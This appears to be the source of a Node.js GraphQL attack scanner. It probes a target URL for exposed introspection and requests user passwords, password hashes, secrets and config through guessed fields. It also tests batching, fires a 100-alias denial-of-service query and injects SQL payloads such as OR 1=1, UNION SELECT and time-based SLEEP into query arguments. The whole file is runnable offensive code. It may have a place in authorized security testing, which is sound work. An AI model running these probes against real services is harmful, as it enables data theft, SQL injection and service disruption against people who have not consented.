#!/usr/bin/env node
/**
 * GRAPHQL SCANNER PRO — Introspection, Injection & Batching Attacks
 * - Schema introspection & analysis
 * - Query batching DoS
 * - Field suggestion enumeration
 * - IDOR via GraphQL queries
 * - SQL injection via GraphQL arguments
 * - Authorization bypass
 */
const axios = require('axios');

class GraphQLScanner {
  constructor(config = {}) {
    this.timeout = config.timeout || 20000;
    this.logger = config.logger || console;
    this.maxDepth = config.maxDepth || 5;
    this.maxFields = config.maxFields || 500;
  }

  async introspectionQuery(targetUrl) {
    const introspectionPayloads = [
      // Standard introspection
      `{__schema{queryType{name}mutationType{name}subscriptionType{name}types{name,kind,description,fields{name,description,args{name,description,type{name,kind,ofType{name,kind}}}}inputFields{name,description,type{name,kind,ofType{name,kind}}}enumValues{name,description}interfaces{name}possibleTypes{name}}}}`,
      // Short version
      `{__schema{types{name,kind,fields{name,args{name,type{name,kind,ofType{name,kind}}}}}}}`,
      // With __type
      `{__type(name:"Query"){name,fields{name,type{name,kind,ofType{name,kind}}}}}`,
    ];

    const endpoints = ['/graphql', '/graphiql', '/v1/graphql', '/api/graphql', '/gql', '/query', '/api'];

    const results = [];

    for (const ep of endpoints) {
      const url = targetUrl.replace(/\/$/, '') + ep;
      for (const query of introspectionPayloads) {
        try {
          const resp = await axios.post(url, { query }, {
            timeout: this.timeout * 2,
            headers: { 'Content-Type': 'application/json' },
            validateStatus: () => true,
          });

          const data = resp.data || {};
          if (data.data?.__schema || data.data?.__type) {
            results.push({
              endpoint: url,
              status: resp.status,
              hasSchema: !!data.data.__schema,
              typeCount: data.data.__schema?.types?.length || 0,
              schema: data.data,
            });
            break; // Found, stop trying other payloads
          }
        } catch (e) {}
      }
    }

    return results;
  }

  async fieldSuggestionAttack(targetUrl) {
    const probes = [
      { query: '{_debug{name}}' },
      { query: '{debug{name}}' },
      { query: '{admin{users{name,email}}}' },
      { query: '{users{nodes{id,name,email,password}}}' },
      { query: '{me{id,name}}' },
      { query: '{viewer{id,name}}' },
      { query: '{node(id:"1"){id}}' },
      { query: '{allUsers{edges{node{id,name,email,passwordHash,isAdmin}}}}' },
      { query: 'query{__type(name:"User"){fields{name}}}' },
      { query: '{secret{value}}' },
      { query: '{config{key,value}}' },
    ];

    const results = [];
    const url = targetUrl.replace(/\/$/, '') + '/graphql';

    for (const probe of probes) {
      try {
        const resp = await axios.post(url, probe, {
          timeout: this.timeout,
          headers: { 'Content-Type': 'application/json' },
          validateStatus: () => true,
        });

        const data = resp.data || {};
        const errors = data.errors || [];
        const hasData = !!data.data && Object.keys(data.data).length > 0;

        if (hasData) {
          results.push({
            query: probe.query,
            status: resp.status,
            hasData: true,
            data: JSON.stringify(data.data).slice(0, 500),
          });
        }

        // Check for field suggestions in errors
        for (const err of errors) {
          if (err.message?.includes('Did you mean') || err.message?.includes('Cannot query field')) {
            const suggestions = err.message.match(/Did you mean "([^"]+)"/g);
            if (suggestions) {
              results.push({
                query: probe.query,
                type: 'field_suggestion',
                suggestions: suggestions.map(s => s.match(/"([^"]+)"/)[1]),
              });
            }
          }
        }
      } catch (e) {}
    }

    return results;
  }

  async batchingAttack(targetUrl) {
    // Batch multiple queries in one request
    const batchedPayload = Array(10).fill(null).map((_, i) => ({
      query: `{ node${i}: __typename }`
    }));

    try {
      const url = targetUrl.replace(/\/$/, '') + '/graphql';
      const resp = await axios.post(url, batchedPayload, {
        timeout: this.timeout,
        headers: { 'Content-Type': 'application/json' },
        validateStatus: () => true,
      });

      const data = resp.data || {};
      const hasBatching = Array.isArray(data) && data.length === batchedPayload.length;

      return {
        batchingEnabled: hasBatching,
        status: resp.status,
        responsesReceived: Array.isArray(data) ? data.length : 1,
      };
    } catch (e) {
      return { batchingEnabled: false, error: e.message };
    }
  }

  async aliasBombAttack(targetUrl) {
    // Alias-based DoS (100+ aliases on same field)
    const aliases = Array.from({ length: 100 }, (_, i) => `a${i}: __typename`).join(' ');
    const query = `{ ${aliases} }`;

    const startTime = Date.now();
    try {
      const url = targetUrl.replace(/\/$/, '') + '/graphql';
      const resp = await axios.post(url, { query }, {
        timeout: this.timeout,
        headers: { 'Content-Type': 'application/json' },
        validateStatus: () => true,
      });

      return {
        vulnerable: resp.status === 200,
        duration: Date.now() - startTime,
        status: resp.status,
        note: resp.status === 200 ? 'Server processed 100+ aliases — potential DoS vector' : 'Server rejected alias bomb'
      };
    } catch (e) {
      return { vulnerable: false, error: e.message, duration: Date.now() - startTime };
    }
  }

  async sqlInjectionProbe(targetUrl, schema) {
    const injPayloads = [
      "' OR 1=1 --",
      "' UNION SELECT 1,2,3 --",
      "' OR '1'='1",
      "1' AND 1=1 --",
      "\" OR 1=1 --",
      "admin'--",
      "' OR SLEEP(2) --",
      "\" OR SLEEP(2) --",
    ];

    const results = [];
    const url = targetUrl.replace(/\/$/, '') + '/graphql';

    for (const payload of injPayloads) {
      const queries = [
        `{ user(id:"${payload}"){id,name} }`,
        `{ users(search:"${payload}"){id,name} }`,
        `query($id:String!){user(id:$id){id,name}}`,
      ];

      for (const query of queries) {
        try {
          const startTime = Date.now();
          const variables = query.includes('$id') ? { id: payload } : undefined;
          const resp = await axios.post(url, { query, variables }, {
            timeout: this.timeout,
            headers: { 'Content-Type': 'application/json' },
            validateStatus: () => true,
          });
          const duration = Date.now() - startTime;

          if (duration > 2000) {
            results.push({
              query, payload, duration,
              finding: 'Time-based SQL injection suspected',
              severity: 'high',
            });
          }

          if (resp.data?.errors) {
            const errStr = JSON.stringify(resp.data.errors).toLowerCase();
            if (errStr.includes('sql') || errStr.includes('syntax') || errStr.includes('database') || errStr.includes('column') || errStr.includes('table')) {
              results.push({
                query, payload,
                finding: 'SQL error in response — potential injection',
                severity: 'high',
                error: resp.data.errors[0]?.message?.slice(0, 200),
              });
            }
          }
        } catch (e) {}
      }
    }

    return results;
  }

  async runFullScan(targetUrl) {
    const results = {
      target: targetUrl,
      started: new Date().toISOString(),
      introspection: null,
      fieldSuggestions: null,
      batching: null,
      aliasBomb: null,
      sqli: null,
    };

    const [intro, fields, batch, alias] = await Promise.allSettled([
      this.introspectionQuery(targetUrl),
      this.fieldSuggestionAttack(targetUrl),
      this.batchingAttack(targetUrl),
      this.aliasBombAttack(targetUrl),
    ]);

    results.introspection = intro.status === 'fulfilled' ? intro.value : [];
    results.fieldSuggestions = fields.status === 'fulfilled' ? fields.value : [];
    results.batching = batch.status === 'fulfilled' ? batch.value : {};
    results.aliasBomb = alias.status === 'fulfilled' ? alias.value : {};

    // SQLi if introspection found data
    if (results.introspection.length > 0) {
      results.sqli = await this.sqlInjectionProbe(targetUrl, results.introspection[0]?.schema);
    }

    const findings = [];
    if (results.introspection.length > 0) findings.push({ severity: 'medium', type: 'introspection_enabled', detail: 'GraphQL introspection is enabled — schema exposed' });
    if (results.fieldSuggestions.length > 0) findings.push({ severity: 'low', type: 'field_suggestion', detail: 'Field suggestion leaks field names' });
    if (results.batching?.batchingEnabled) findings.push({ severity: 'medium', type: 'batching', detail: 'Query batching enabled — potential rate limiting bypass' });
    if (results.aliasBomb?.vulnerable) findings.push({ severity: 'high', type: 'alias_bomb', detail: 'Alias-based DoS possible — 100+ aliases processed' });
    if (results.sqli?.length > 0) findings.push(...results.sqli.map(s => ({ severity: s.severity, type: 'graphql_sqli', detail: s.finding, evidence: s })));

    results.findings = findings;

    return results;
  }
}

module.exports = GraphQLScanner;
